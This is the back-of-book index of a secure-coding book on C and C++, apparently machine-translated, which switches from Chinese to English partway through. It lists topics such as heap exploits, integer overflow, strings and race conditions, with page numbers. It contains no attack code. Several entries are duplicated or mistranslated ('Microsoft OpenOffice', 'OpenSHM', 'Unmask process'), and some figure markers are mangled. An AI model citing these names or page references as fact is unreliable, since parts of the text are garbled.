- 堆耗尽, 153–155
- 堆内存
  - 随机化, 在 Windows 中, 113
  - Win32 API, 197, 197f
- 基于堆的利用, 146。另请参见动态内存管理
- 基于堆的漏洞
  - 缓解策略, 212–222
  - RtlHeap, 196–212
- Helgrind 工具, 471
- Hi, 定义, 30
- 萨姆·霍夫切瓦, 514, 514n
- 奥德·霍罗维茨, 198
- 艾伦·豪斯霍尔德, 514–515
- 迈克尔·霍华德, 298
- HP Fortify 静态代码分析器, 344
- 超线程, 354

- 输入验证, 102, 497–498, 500, 518
- 内部人员, 作为威胁, 9
- 指令指针 (eip), 57
  - 修改, 125–127
- Insure++, 221
- int, 232
  - 最小宽度, 237
- int 类型, 38–39
- 整数
  - 字符类型, 240–241
  - 编译器和平台特定的整数限制, 228, 228t
  - 数据类型, 226–246
    - 抽象, 291–292
    - 选择, 289–291
  - 定义, 225
  - 错误条件, 242t, 255t–256t。另请参见整数溢出
    - 转换错误, 285, 288
    - 异常条件错误, 256–257, 257t
    - 整数类型范围错误, 288
    - 非异常整数逻辑错误, 287–288
    - 符号错误, 251, 254
    - 截断错误, 251, 254, 256–257, 257t, 259–260, 285–287, 288
  - 扩展, 226, 241
- int, 232
  - 最小宽度, 237
- intmax_t, 243–244
- intptr_t, 245
- long int, 232
  - 最小宽度, 237
- long long int, 232
  - 最小宽度, 237
- 缓解策略, 288–306
  - 抽象数据类型, 291–292
  - 任意精度算术, 292–293
  - 仿佛无限范围 (AIR) 整数模型, 303–304
  - GCC -ftrapv 标志, 300–301
  - GNU 多精度算术库 (GMP), 292
  - 整数类型选择, 289–291
  - Java BigInteger, 292
  - Microsoft Visual Studio c4244 警告, 305
  - Microsoft Visual Studio 运行时错误检查, 106, 300
  - modwrap 语义, 302
  - 溢出检测, 299–300
  - 后条件测试, 297
  - 前条件测试, 295–297
  - 范围检查, 288, 293–295
  - 受限范围用法, 302–303
  - 饱和语义, 302
  - 安全整数库, 297–299
  - 源代码审计, 306
  - 静态分析, 304–305
  - 测试, 305–306
- 类型安全, 292
- 可验证的范围内操作, 301-303
- 反码, 232, 233, 234-235, 235t
- 操作, 256-283
  - 加法, 260-267
  - 赋法, 258-260
  - 数据并行性和, 357-358
  - 除法和余数, 274-279
    - 错误检测, 275-276
    - 后条件, 277-279
    - 前条件, 276-277
  - 与异常条件错误, 256-257, 257t
  - 乘法, 269-274
    - 从较大类型向下转换, 272-273
    - 使用状态标志的后条件测试, 270-272
    - 一般前条件测试, 273-274
  - 移位, 279-283
  - 减法, 267-269
    - 使用状态标志的后条件测试, 267-268
  - 可验证的范围内, 301-303
- 运算符
  - 可能导致溢出的, 239, 239t-240t
  - 可能导致回绕的, 231, 231t
- 紧凑型, 358
- 用于控制宽度的平台无关类型, 245
- 平台特定类型, 245-246
- ptrdiff_t, 242-243
- 范围检查, 293-295
- 与整数回绕漏洞, 284-285
- 表示, 226-227
  - 的比较, 234-235, 235t
  - 填充位, 226-227
  - 精度, 227
  - 宽度, 227, 237
- rsize_t, 289-290
- 涉及的安全缺陷, 225-226, 283
- 移位, 279-283
  - 算术 (有符号), 281, 281t
  - 左移, 279-281, 280t, 283
  - 逻辑 (无符号), 281, 281t
  - 右移, 279, 281-282
- short int, 232
  - 最小宽度, 237
- 符号-数值, 232, 234-235, 235t
- 有符号, 231-235, 240-241
  - 范围, 235-237, 235t-236t, 236t
- signed char, 232, 240
  - 最小宽度, 237
- size_t, 242, 289-291
- 标准, 226, 232
- 向零截断, 274
- 补码, 232-233, 234-235, 234t/234t, 235t, 239
- 与一元否定 (-), 279
- 向无符号转换, 254, 255f
- typedef, 241
- uintmax_t, 243-244
- uintptr_t, 245
- 一元否定 (-), 279
- 无符号, 227-229, 240-241
  - 向补码转换, 251, 251f
- unsigned char, 232, 240-241
- 漏洞, 283-288。另请参见整数回绕
  - 转换错误, 285
  - 非异常整数逻辑错误, 287-288
  - 截断错误, 285-287
- 整数转换, 246-256
  - 显式, 246
  - 隐式, 246, 256
  - 与符号丢失, 251, 254, 256
  - 与值丢失, 251, 254, 256
  - 提升, 247-249
  - 等级, 246-247
  - 从有符号类型, 253-255, 255t-256t
    - 精度丢失, 253, 255t-256t
    - 向无符号, 253-255, 255t-256t
  - 从无符号类型, 250-253, 253t
    - 精度丢失, 250, 252t
    - 向有符号, 250-252, 252t
  - 通常算术, 249
- 整数溢出, 237-239, 239t-240t, 256-257, 257t, 261, 288
  - 检测, 299-300
  - 严格, 294-295
  - 有符号
    - 由加法导致, 261-262
    - 避免或检测, 262-265
    - 从较大类型向下转换, 265
    - 使用状态标志的后条件测试, 263-264
    - 一般前条件测试, 264-265
    - 补码前条件测试, 264
    - 由除法导致, 274
    - 检测和避免, 276-279
    - 由乘法导致, 269
    - 检测或避免, 271-274
    - 由减法导致
      - 避免或检测, 268
      - 前条件测试, 268
- 整数回绕, 229-231, 256-257, 257t, 283-285
  - 由加法导致, 261
  - 避免或检测, 265-267
  - 后条件测试, 266-267
  - 使用状态标志, 265-266
  - 前条件测试, 266
  - 由乘法导致, 检测或避免, 271-274
  - 由减法导致



- 避免或检测, 269
- 后条件测试, 269
- 使用状态标志的后条件测试, 269
- 前条件测试, 269
- 知识产权，盗窃, 9
- 接口，可利用的, 500–501, 501f
- 国际化，格式化输出漏洞, 331
- 互联网安全术语表，第 2 版, 483
- 互联网安全系统安全公告, 349
- 进程间通信（IPC）机制, 459
- intmax_t, 243–244
- intptr_t, 245
- I/O。另见 文件 I/O
- iOS。ASLR（地址空间布局随机化）, 116
- iostream, 341–342
- islower() 函数, 21
- ISO/IEC
  - 9899:1990, 20
  - 9899:1999, 482
  - 14882:2011, 20
  - 24731, 74
  - TR 24731-1, 282, 299, 483
  - TR 24731-2, 76–77, 87–88, 92, 93, 99, 483
  - TS 17961 C 安全编码规则, 15, 217, 483, 509–510
    - 符合性测试套件, 510
- IsPasswordOK(), 51–53, 52f
  - 存在的安全缺陷, 52–53, 53f, 59–64, 62f, 63f
- istream 类, 46
- 迭代器, 81
  - 无效, 81–82

## J

- Java, 25
- Java BigInteger, 292
- Java 原生接口（JNI）, 25
- jemalloc 内存管理器, 216–217
- JIT。另见 即时（JIT）编译器
- jmp_buf 类型, 134–136
- 琼斯，理查德, 506
- JPEG 文件，注释字段，无符号整数绕回漏洞, 283–284
- 即时（JIT）编译器，以及 W^X 策略, 114–115

## K

- 坎普，保罗-亨宁, 213。另见 phkmalloc
- 凯利，保罗, 506
- Kerberos
  - 缓冲区溢出漏洞, 118
  - 双重释放漏洞, 224
- Klocwork, 506
- 克努斯，唐纳德, 181–182
- K&R。另见 《C 程序设计语言》

## L

- 拉姆，莫妮卡, 506
- 最后谵妄阶段（LSD）研究小组, 2
- LDRA, 506
- 利亚，道格, 146
  - 内存分配器（dlmalloc）, 182–191。另见 dlmalloc
  - lea 指令, 65–66
- 最少共用机制, 489, 492
- 最小权限原则, 70, 489–492, 494
- 旧版代码，C 和 C++, 24
- 莱斯克，M. E., 309n
- libpng 库, 155–156
- Libsafe, 107
- libsafe 库, 496
- Libverify, 107
- Linux, 26
  - 地址空间布局随机化, 112
  - 支持的文件系统, 404
  - PaX 补丁, 112, 115–116
- 活锁, 462
- Lo，定义, 30
- 加载有效地址（lea）指令, 65–66
- 区域设置, 32
- 锁卫士, 375
- long int, 232
  - 最小宽度, 237
- long long int, 232
  - 最小宽度, 237
- longjmp() 函数, 134–136
- 旁路列表, 200, 200f; 212
- LSD（最后谵妄阶段研究小组）, 2

## M

- Mac OS X
  - ASLR（地址空间布局随机化）, 116
  - 支持的文件系统, 404
- 邮件传输代理（MTA），权限管理, 424
- main() 函数, 43
- malloc() 在成功和错误时的返回值, 217, 217f
- malloc() 函数, 151–155, 173, 181
- 曼纳达塔，普拉蒂亚, 517
- mbstowcs(), 35
- MDAC。另见 Microsoft 数据访问组件（MDAC）
- Memcheck, 219–221
- memcpy() 函数, 39, 100
  - 以及对象大小检查, 104–105
- memcpy_s() 函数, 100
- memmove() 函数, 100
- memmove_s() 函数, 100
- 内存。另见 动态内存管理
  - 块, 201–202, 201f
  - 双重释放, 157, 158, 160
  - RtlHeap, 208–211
  - 已释放
    - 访问, 217
    - 引用, 156–157
    - 写入，dmalloc, 195–196
    - 写入，RtlHeap, 207–208
  - 释放, 217
  - 多次, 157–158, 176–179, 218
  - 堆
    - 随机化，在 Windows 中, 113
    - Win32 API, 197, 197f
  - 管理模式，字符串处理函数, 73
  - 覆盖, 326–331
  - 进程，组织, 54, 55f
    - 数据声明及, 123
    - 只读, 54
  - 栈，随机化，在 Windows 中, 113
  - 未初始化，引用, 218
  - 虚拟，Win32 API, 196–197, 197f
  - 零长度分配, 159–160
- 内存栅栏, 368, 378–379
- 内存泄漏, 158, 177
  - 自动检测, 158
  - 检测
    - Insure++, 221
    - Purify, 218
    - Valgrind 工具, 221
- 内存管理器, 146, 180–182
- memset() 函数, 152
- memset_s() 函数, 152
- 消息队列, 380
- 梅西耶，马特, 498
- Metasploit 项目, 3
- 迈耶斯，斯科特, 341
- Microsoft 数据访问组件（MDAC），缓冲区溢出漏洞, 223
- Microsoft Office，其中的漏洞，SDL 和, 474, 475f
- Microsoft OpenOffice，其中的漏洞，SDL 和, 474, 475f
- Microsoft 安全公告
  - MS02-65, 223
  - MS03-026, 2
- Microsoft Visual Studio。另见 Visual Studio
- Microsoft Windows。另见 Windows
- 米勒，巴顿, 514
- MIT krb5 库, 213
- MIT krb5 安全公告 2004-002, 224
- 缓解措施，定义, 17
- 缓解陷阱，并发, 384–398
- 缓解策略
  - 应用程序, 474
  - 广泛, 473
  - 缓冲区溢出，检测和恢复, 72, 101–102
  - 并发, 368–384
    - 原子操作, 376–378
    - 并发代码属性, 383–384
    - 数据竞争, 370–371
    - 先行发生, 371
    - 不可变数据结构, 383
    - 锁卫士, 375
    - 无锁方法, 379–380
    - 内存屏障（栅栏）, 378–379
    - 内存模型, 368–370
    - 消息队列, 380
    - 互斥量, 374–375
    - 可重入函数, 383–384
    - 宽松原子操作, 371
    - 信号量, 379
    - 同步原语, 371–374
    - 线程安全, 383–384
  - 动态内存管理, 212–222
  - 文件 I/O, 461–471
    - 原子操作, 463
    - 检查符号链接, 464–467
    - chroot 监狱, 470
    - 关闭竞争窗口, 462–467
    - 容器虚拟化, 470
    - 控制对竞争对象的访问, 469–471
    - 动态分析工具, 471
    - 消除竞争对象, 467–469
    - 暴露控制, 470–471
    - 文件描述符与文件名, 468–469
    - Helgrind 工具, 471
    - 互斥迁移, 462
    - 最小权限原则, 469
    - 竞争检测工具, 471
    - 重新打开文件, 463–464
    - 安全目录, 470
    - 共享资源, 467–468
    - 静态分析工具, 471
    - Thread Checker, 471
    - 线程安全函数, 462–463
  - 格式化输出, 337–348
    - C11 附录 K 边界检查接口, 340–341
    - 编译器检查, 342–343
    - 对静态内容的动态使用, 338–339
    - 从格式字符串中排除用户输入, 338
    - Exec Shield, 346
    - FormatGuard, 346–347
    - iostream 与 stdio, 341–342
    - 修改可变参数函数实现, 344–346
    - 限制写入的字节数, 339–340
    - 静态二进制分析, 347–348
    - 静态污点分析, 343–344
    - 测试, 342
    - -Wformat 标志, 343
    - -Wformat-nonliteral 标志, 343
    - -Wformat-security 标志, 343
  - 基于堆的漏洞, 212–222
  - 整数, 288–306
    - 抽象数据类型, 291–292
    - 任意精度算术, 292–293
    - 仿佛无限范围（AIR）整数模型, 303–304
    - GCC -ftrapv 标志, 300–301
    - GNU 多精度算术库（GMP）, 292
    - 整数类型选择, 289–291
    - Java BigInteger, 292
    - Microsoft Visual Studio C4244 警告, 305
    - Microsoft Visual Studio 运行时错误检查, 106, 300
    - modwrap 语义, 302
    - 溢出检测, 299–300
    - 后条件测试, 297
    - 前条件测试, 295–297
    - 范围检查, 288, 293–295
    - 受限范围用法, 302–303
    - 饱和语义, 302
    - 安全整数库, 297–299
    - 源代码审计, 306
    - 静态分析, 304–305
    - 测试, 305–306
    - 类型安全, 292
    - 可验证的范围内操作, 301–303
  - 指针子缓冲区, 139–142
  - 竞争条件, 461
  - 字符串, 72–83
    - C11 附录 K 边界检查接口, 73–76, 282, 340–341
    - C++ std::basic_string, 80–81
    - 检测和恢复, 101–102
    - 动态分配函数, 76–80
    - 输入验证, 102
    - 使字符串对象引用失效, 81–83
    - 对象大小检查, 102–106
    - 运行时保护, 101–117
- mkstemp 函数，安全和不安全的用法, 461
- mkstemp() 函数, 431–432
- mkstemp 函数，安全和不安全的用法, 461
- 模式，文件打开, 409–410
- Modula 3, 20
- 莫尔，H. D., 3
- 莫里斯蠕虫, 117
- msblast.exe, 4
- MTA。另见 邮件传输代理（MTA）
- 多字节字符集, 32。另见 UTF-8
- 多字节字符串, 32
- 乘法运算, 269–274
- 多线程, 354–355, 368
- 互斥量, 374–375。另见 命名互斥对象





## N

- 命名互斥对象，457–458
- 命名管道，407
- 命名信号量，457–458
- NASA。另见 美国国家航空航天局 (NASA)
- 美国国家航空航天局 (NASA)，针对的高级持续性威胁攻击，10
- 美国国家标准与技术研究院 (NIST)，静态分析工具博览会 (SATE)，509
- 国家漏洞数据库 (NVD)，由其编目漏洞，11, 11f
- 负零，234
- NEON 指令，357
- NetBSD 安全公告 2000-002，284
- 网络管理员，定义，13
- new 表达式，162–163, 172–173, 175
  - 错误用法，172
  - nothrow 形式，172
- new 处理程序，167–168
- NIST。另见 美国国家标准与技术研究院 (NIST)
- 不可执行 (NX) 位，114
- 规范化，499–500
- NTBS (以 null 结尾的字节字符串)，36–37
- NTMBS (以 null 结尾的多字节字符串)，36
- 空字符，32, 34, 332
- 空指针，212
- 以 null 结尾的字节字符串 (NTBS)，36–37
- 以 null 结尾的多字节字符串 (NTMBS)，36
- NVD。另见 国家漏洞数据库 (NVD)
- NX (不可执行) 位，114

## O

- 对象指针，121, 124–125
- Objective-C，20
- 已过时的特性，162
- 现成软件，495–496
- on_exit() 函数，133–134
- 开放式设计，489, 490
- OpenBSD，215–216
  - 安全选项，216, 216f
- open() 函数，410–411, 411f
  - 与文件创建，453–456
  - 与权限，429–431
- open_memstream() 函数，78
- OpenSHM
  - 特权提升漏洞，418
  - 安全外壳实现，487–488, 487f
- open_wmemstream() 函数，78
- 操作系统，26
  - 与运行时保护策略，111–116
  - 检测与恢复，111–113
- operator delete() 函数，163, 164, 168–169, 173, 174
- operator delete[]() 函数，163, 168, 173–175
- operator new，162–163
- operator new() 函数，163, 164, 173–175
  - 与成员 new() 函数，未正确配对，175
- operator new[]() 函数，163, 173–175
- 越界存储，304
- _output() 函数，318–319
- 过度对齐类型，148

## P

- 填充位，226–227
- 页，在 Win32 虚拟内存 API 中，196
- 并行性，355–359
  - 可实现的，与程序结构，360, 360/
  - 阿姆达尔定律，361, 362/
  - 数据，357–359, 357/
  - 限制，360, 361/
  - 与性能目标，359–361
  - 任务，359, 359/
  - 与工作跨度比，360, 361/
- passwd 程序，422
- 路径，规范的，499–500
- 路径等效错误，435–437
- 路径名，405–406, 406/
  - 绝对，405–406, 432
  - 规范化，439–442
  - 相对，406, 432, 435
  - 解析，432
- PCLint，506
- 渗透测试，513
- 权限
  - 定义，413
  - 管理，428–432
  - 新创建文件上，429–432
- Pethia, Richard，4
- 钓鱼，9
- phkmalloc，213–215。另请参见 OpenBSD
  - 安全影响，214, 214/
- ping 程序，423–424
- 配置定位 new，163
  - 正确和错误用法，175–176
- PLT (过程链接表)，129
- 指针，30, 31
  - 数据，121, 124–125
  - 伪装的，与垃圾回收，169–170
  - 函数，121, 123–124
    - 解码，140–142
    - 解密，140
    - 编码，140–142
    - 加密，140
  - 危险，395–396
  - 无效
    - 解引用，155–156
    - 由库函数形成，218
  - 指向成员类型，121
  - 空，212
    - 解引用，155–156
  - 对象，121, 124–125
  - 超出域，解引用，217
  - 安全派生，170
  - 安全，管理，170–171
  - 智能，178–179
    - 引用计数，178–179
  - 指向宽字符串，34
- 指针运算，260, 304
- 指针欺骗
  - 定义，121
  - 缓解策略，139–142
- `pointer_safety`，170
- 可移植性，C 和 C++，23–24
- 可移植可执行 (PE) 文件，129, 207, 207n
- 《可移植 I/O 包》(Lesk)，309n
- POSIX
  - 文件描述符，410–411
  - 打开和关闭文件函数，410–411
  - 线程库，368
  - umask 进程，429–432, 430/
- 保持，与类型安全，24
- 预防，506, 512
- `print()` 函数，309, 314
- 特权
  - 适当的，420
  - 更改，417–421
  - 定义，413
  - 放弃，418, 425–426
    - 撤销顺序，426
  - 提升的，418
  - 提升，418
  - 最小特权，489–492, 494
  - 管理，相关漏洞，427–428
  - 管理函数，419–421
  - 管理，422–428
  - 进程，415–417
  - 分离，489, 490
- 过程链接表 (PLT)，129
- 进程，定义，54
- 进程环境块 (PEB)，198, 199/
- 进程组 ID，416
- 进程内存，组织，54, 55/
  - 与数据声明，123
- 进程特权，415–417
- 进程用户 ID，415–416
- 程序员，定义，13
- 编程语言
  - C 的替代品，25
  - 流行度
    - 长期趋势，18, 19†
    - TIOBE 指数，17–18, 18†

## Q

- 质量管理，软件开发，479–480
- 质量需求工程，483–485

## R

- 竞争条件，362–364, 450–461
  - 与规范化，441
  - 状态更改属性，363, 469
  - 与并发属性，363
  - 检测
    - 动态分析工具，471
    - 静态分析工具，471
    - 使用检查-使用-检查模式，465–466
  - 与独占访问，456–458
  - 与文件相关，消除，467–469
  - 来自 GNU 文件实用程序，451
  - 与共享目录，458–461
  - 与共享对象属性，363
  - 检查时间，使用时间 (TOCTOU)，451–453, 455
  - 相关漏洞，缓解策略，461
- 竞争对象
  - 控制访问，469–471
  - 消除，467–469
- 竞争窗口，451
  - 关闭，462–467
  - 临界区，363
  - 定义，363
  - 识别，363
- RAII。另见 资源获取即初始化 (RAII)
- rand() 函数，285
- 随机 XOR 金丝雀，109
- 范围检查，整数，293–295
- 整数范围，235–237, 235†–236†, 236†
- 只读存储器，54
- 实际组 ID (RGID)，416
- 实际用户 ID (RUID)，415–417
- realloc，成功和错误时的返回值，217, 217†
- realloc() 函数，146, 149, 153, 159–162
- realpath() 函数，440–441, 495–496
- 可重入函数，383–384
- 引用计数智能指针，178–179
- 区域，在 Win32 虚拟内存 API 中，196
- 相对路径名，406, 432, 435
- 远程登录，117–118
- 远程过程调用 (RPC)，缓冲区溢出漏洞，2–3, 2n
- 资源获取即初始化 (RAII)，165–166, 375
- 资源耗尽攻击，158
- 面向返回编程，71–72
- 风险评估。另见 威胁评估
- rlogin 程序，117–118
- ROSE，304–305, 506–507
- RPC (远程过程调用)，缓冲区溢出漏洞，2–3, 2n
- RTL (运行时链接器)，129
- RtlHeap，146, 146n
  - 缓冲区溢出，202–207
  - 数据结构，198–202
    - 空闲链表，198–200, 200f
    - 旁路链表，200, 200f, 212
    - 内存块，201–202, 201f
    - 进程环境块，198, 199f
  - 双重释放漏洞，208–211
  - 基于堆的漏洞，196–212
    - 与写入已释放内存，207–208
- 运行时分析工具，218–222
- 运行时边界检查器，106–108, 506
- 运行时错误检查
  - 编译器生成，106, 300–301
  - GCC -ftrapv 标志，300–301
  - Microsoft Visual Studio，106, 300
- 运行时链接器 (RTL)，129
- 运行时保护策略，101–117
  - 进展 (未来方向)，116–117
  - 操作系统，111–116
- 运行时约束处理程序，75–76, 299–300
- RUS-CERT 公告 2002-08-02，284
- Ruwase, Olaoluji，506

## S

- Safe-Secure C/C++ (SSCC)，116–117, 117f, 505–506, 507f
- SAFE SEH，138, 138n
- 净化，500。另请参见 黑名单；白名单
- 保存的设置组 ID (SSGID)，416
- 保存的设置用户 ID (SSUID)，415–416
- SCADA (监控控制与数据采集)，针对的恐怖主义威胁，10
- 标量寄存器，357
- SCALA (源代码分析实验室)，510–511
- Scott, Roger，512
- SDL。另见 安全开发生命周期 (SDL)
- Secunia 公告 SA15535，349
- 安全设计模式，488
- 安全包装器，496
- 安全
  - 开发要素，12





- 独立评审，516-517
- 操作元素，12
- 需求，481-486
- 安全分析师，定义，13
- 安全概念，12-17，13f
- 安全开发生命周期 (SDL)，474-480，474f，505。另见 简化的 SDL
- 安全缺陷
  - 定义，14
  - 消除，17
  - 与漏洞，15
- 安全策略
  - 定义，14
  - 显式，14
  - 隐式，14
- 安全质量需求工程 (SQUARE)，483-485
- 安全研究人员，定义，14
- 安全跟踪器警报 ID 1014084，349
- 安全培训，480-481
- 安全使用/滥用用例，485，485f，486f
- SecurityFocus Bugtraq ID 1387，348
- SEH。参见 结构化异常处理 (SEH)
- 信号量，379。另见 命名信号量
- Sendmail，漏洞，428
- 特权分离，489，490
- SESS (安全软件教育峰会)，480-481
- setegid() 函数，419，425
- seteuid() 函数，419-421
- Setgid 程序，422
- setgid() 函数，425
- setjmp() 宏，134-135
- setlocale() 函数，32
- setresgid() 函数，425
- setresuid() 函数，419，421
- setreuid() 函数，419，421
- Setuid 程序，422-428
- setuid() 函数，419-428
- Set-user-ID-root 程序，422-424
- Shacham, Hovav，72
- Shannon, Gregory E.，11
- 共享目录，458-461
- Shellcode，64
  - 注入的，位置，69
- 移位状态
  - 初始，32
  - 特定于区域设置，32
- short int，232
  - 最小宽度，237
- 快捷方式，453
- 信号，在除法错误管理中，278-279
- 信号处理程序，并发问题与，354-355
- signed char，37-38，232，240-241
  - 最小宽度，237

- 有符号整数，231–235，240–241
  - 范围，235–237，235f–236f，236f
- Microsoft SDL 的简化实现，475
- 简化的 SDL，资源和工具映射到，475，475f–476f
- 单指令流多数据流 (SIMD) 计算，148–149，357
- sizeof(array)，31，40
- sizeof 运算符，31–32
- snprintf() 函数，340
- 智能指针，178–179
- snprintf() 函数，45，314，339–340
- 套接字，407
- 软件，现成的，495–496
- 软件组件，12
- 软件缺陷，14–15
  - 定义，14
  - 每千行代码，27
  - 静态分析，512
- 软件开发
  - 架构和设计，486–503
  - 黑名单，501–502
  - 代码审计，515
  - 数据清理，500
  - 缺陷清除，479–480
  - 防御纵深，511–512
  - 模糊测试，513–515
  - 指南和检查表，516
  - 实现，503–512
  - 独立安全评审，516–517
  - 输入验证，497–498
  - 渗透测试，513
  - 规划，477–479，478f
  - 质量管理，479–480
  - 需求，481–486
  - 安全启动，477–479，478f
  - 安全包装器，496
  - 安全原则，488–493
    - 完全中介，488–489，490f
    - 机制简约，488–489
    - 安全缺省，488–489
    - 最少共同机制，489，492
    - 最小特权，489–492，494
    - 公开设计，489，490
    - 心理可接受性，489，492–493
    - 特权分离，489，490
  - 测试，503
  - 威胁建模，493–494
  - 跟踪，477–479，478f
  - 信任边界，498–501
  - TSP-Secure，477–480
  - 确认，500
  - 验证，512–517
  - 与现有代码中的漏洞，495–496
  - 白名单，502–503
- 软件安全，面临的威胁，11–12
- 源代码，12–13
  - 审计，515
  - 针对整数范围错误，306
- 源代码分析实验室 (SCALE)，510–511
- SourceForge，511，511n
- 特殊文件，406–407，445
- 企业间谍。参见 竞争情报专业人员
- 自旋锁，398，457
- Splint，305
- sprintf() 函数，43，45–47，77，309，314，339–340
- SQUARE。参见 安全质量需求工程 (SQUARE)
- sscanf() 函数，77
- SSCC。参见 安全可靠 C/C++ (SSCC)
- SSE。参见 流式 SIMD 扩展 (SSE)
- SSP。参见 栈破坏保护器 (ProPolice)
- StackShield，143
- 栈
  - 与调用子程序，55–56，56f
  - 管理，55–59，55f
  - 不可执行，113
  - 随机化，332–337
    - 击败，332–333
    - Exe Shield 与，346
  - 破坏，59，60f，61f。另见 栈破坏保护器 (ProPolice)
  - 结构，55，55f
  - 栈破坏保护器 (ProPolice) 与，110，111f
- 栈缓冲区溢出检测，108–109
- 栈金丝雀，108–109
- 栈内存，随机化，在 Windows 中，113
- 栈指针，57
- StackGap，116
- StackGuard，108，109，143
- 栈破坏保护器 (ProPolice)，108，110，111f
- 标准库错误，检测和处理，217
- 标准模板库 (STL)，经检查的实现，82
- 标准，安全编码，481–483
- 状态相关编码，32
- stat() 函数，449–450
- 静态分析，217–218，304–305
  - 针对格式字符串漏洞，343–344
  - 与实现，506–510
  - 在竞态条件检测中，471
  - 线程角色分析，382–383
  - 与验证，512
- 静态断言，273
- 静态二进制分析，347–348
- -std 标志，27
- std::bad_array_new_length，166–167
- std::basic_string，36
- __stdcall，313

- stdio，341-342
- std::stream 类，46
- std::string 类，80-81
- 粘滞位，415
- STL (标准模板库)，经检查的实现，82
- 存储持续期，147，162
  - 已分配，147
  - 动态，162
- strcat() 函数，43，49，73，89，93t，94
- strcat_s() 函数，73，90-92，93t
- strcmp() 函数，51-53
- strcpy() 函数，43-44，48，66-67，67t-68t，73，89-90，92t，94
  - 与对象大小检查，104-105
- strcpy_s() 函数，73，90-92，92t
- strdup() 函数，45，92，92t
- 流
  - 与内存缓冲区关联，77-78
  - 打开，以写入内存，78-79
- 流文件，408
- 流式 SIMD 扩展 (SSE)，148-149，357
- 严格符合的程序，23
- 字符串
  - 在 C++ 中，36-37
  - 连接，43-47
  - 连接函数，89-93，93t
  - 复制函数，89-92，92t
  - 复制，43-47
  - 数据类型，30-32
  - 定义，30
  - 错误条件，42-50
  - 空终止错误，48-49
  - 差一错误，47
  - 字符串截断，49
  - 无界字符串复制，42-47
  - 不使用函数，49-50
  - 长度，30，30f，40
    - 定义，31
  - 缓解策略，72-83
    - C11 附录 K 边界检查接口，73-76，282，340-341
    - C++ std::basic_string，80-81
    - 检测和恢复，101-102
    - 动态分配函数，76-80
    - 输入验证，102
    - 使字符串对象引用失效，81-83
    - 对象大小检查，102-106
    - 运行时保护，101-117
  - 多字节，32
  - 空终止，36-37，48-49
    - 定义，31
  - 指针，30
  - 大小调整，39-41
  - 存储，76

- 符号验证技术 (Yu 等人)，306
- 截断连接函数，93-99，99f
- 截断复制函数，93-99，99f
- 截断，49
- 值，30
- 漏洞和利用，50-72，117-118
- 宽字符，33-34
  - 大小调整，40-41
- 字符串类，36-37
- 字符串字面量，34-36
- 字符串处理函数，73，84-101
  - strcat() 函数，90，93f，98，99f
  - strcpy() 函数，90，92f，96，99f
  - strlen() 函数，31，37，40-41，44，48，100-101
  - strncat() 函数，49，73，93-95，93f，98，99f
  - strncat_s() 函数，73，95，97-98，99f
  - strncpy() 函数，48-49，73，90，92f，93-95，96，99f
  - strncpy_s() 函数，73，95-98，99f
  - strndup() 函数，99，99f
  - strnlen() 函数，101
  - strnlen_s() 函数，100-101
  - strtok() 函数，49
- 结构化异常处理 (SEH)，136-139，277-278
- 子对象，148
- 子程序，调用，55-56，56f
- 安全软件教育峰会 (SESS)，480-481
- Sun tarball 漏洞，152
- 受监管环境，496
- 监控控制和数据采集 (SCADA)，恐怖主义威胁，10
- 补充组 ID，416，426-427
- svchost.exe，4
- 符号链接，406，437-439，437f，452-453
  - 检查，464-467
- symlink() 系统调用，437
- SYN 洪水攻击，4，4f
- syslog() 函数，314
- 系统管理员，定义，13
- 系统调用包装器，并发漏洞，400-401
- 系统默认异常处理，136-137，139
- 系统集成商，定义，13
- Systrace，496
  - 并发漏洞，400

## T

- 污染值，51
- tar 程序，152，152f
- tar 实用程序，152
- 目标，分析和缩减，494-495
- 目标大小，定义，31
- 任务并行，359，359f
- tcp_wrappers 包，502-503
- 安全软件开发团队软件流程 (TSP-Secure)，477-480





- TEBs。参见 Thread environment blocks (TEBs)
- Temporary file(s)
  - and appropriate privileges, 460, 461t
  - create without replace, 460, 461t
  - creation functions, 459–460, 461t
  - creation in shared directories, 459–460, 461t
  - and exclusive access, 460, 461t
  - and removal before termination, 460, 461t
  - with unique and unpredictable file names, 459–460, 461t
- Terrorists。另请参阅 Attackers
  - as threat, 10
- Thread Checker, 471
- Thread environment blocks (TEBs), 198
- Thread role(s), 381, 381n
- Thread role analysis, 380–383
  - annotation language, 381–382
  - static analysis, 382–383
- Thread safety, 368–370, 383–384
- Thread support, 368
- Thread usage policies, 380–381
- Thread-safe functions, 462–463
- Threat(s)
  - competitive intelligence professionals as, 9–10
  - criminals as, 9
  - definition, 8
  - hackers as, 8–9
  - information warriors as, 10
  - insiders as, 9
  - to software security, 11–12
  - terrorists as, 10
- Threat assessment, 5–12
- Threat modeling, 493–494
- Threat Modeling Tool, 494, 494n
- Time of check, time of use (TOCTOU), 401, 451–453, 455
- Time-of-audit-to-time-of-use (TOATTOU), 401
- Time-of-check-to-time-of-use (TOCTTOU), 401
- Time-of-replacement-to-time-of-use (TORTTOU), 401
- TIOBE index, 17–18, 18t
- TIS。参见 Tool Interface Standards committee (TIS)
- tmpfile function, secure and insecure use of, 461t
- tmpfile_s function, secure and insecure use of, 461t
- tmpnam function, secure and insecure use of, 461t
- tmpnam_s function, secure and insecure use of, 461t
- TOATTOU。参见 Time-of-audit-to-time-of-use (TOATTOU)
- TOCTOU。参见 Time of check, time of use (TOCTOU)
- TOCTTOU。参见 Time-of-check-to-time-of-use (TOCTTOU)
- TooFar, definition, 30
- Tool Interface Standards committee (TIS), 127–128, 128n
- TORTTOU。参见 Time-of-replacement-to-time-of-use (TORTTOU)
- Training, in secure coding, 480–481
- Trampoline(s), 206–207
- Truncation toward zero, 274

- Trust boundaries, 498–501, 499f
- Tsize, definition, 31
- TSP-Secure, 477–480
- Type safety, 24
  - preservation and, 24
  - progress and, 24
- typedefs, 241

## U

- uadd() function, 298
- UFS。参见 UNIX file system (UFS)
- Unmask process, 429–432, 430f
- Unhandled exception filter, 206–207
- Unicode, wide-character format string vulnerability, 332
- Uniform resource locator。参见 URL
- UNIX
  - file permissions, 413–415, 414f
  - process memory organization, 54, 55f
  - data declarations and, 123
- UNIX file system (UFS), 404–405
- unsigned char, 37–39, 232, 240–241
- Unsigned integer(s), 227–229, 240–241
  - to two's complement conversion, 251, 251f
- URL, host and path name in, 435
- Usability problems, 489, 492–493
- US-CERT
  - Technical Cyber Security Alert
    - TA04-147A, 222
    - TA04-247A, 224
  - Vulnerability Note, VU#132110, 390
- Use/misuse cases, 485, 485f, 486f
- User ID (UID), 413
- User name, 413
- UTF-8, 32–33
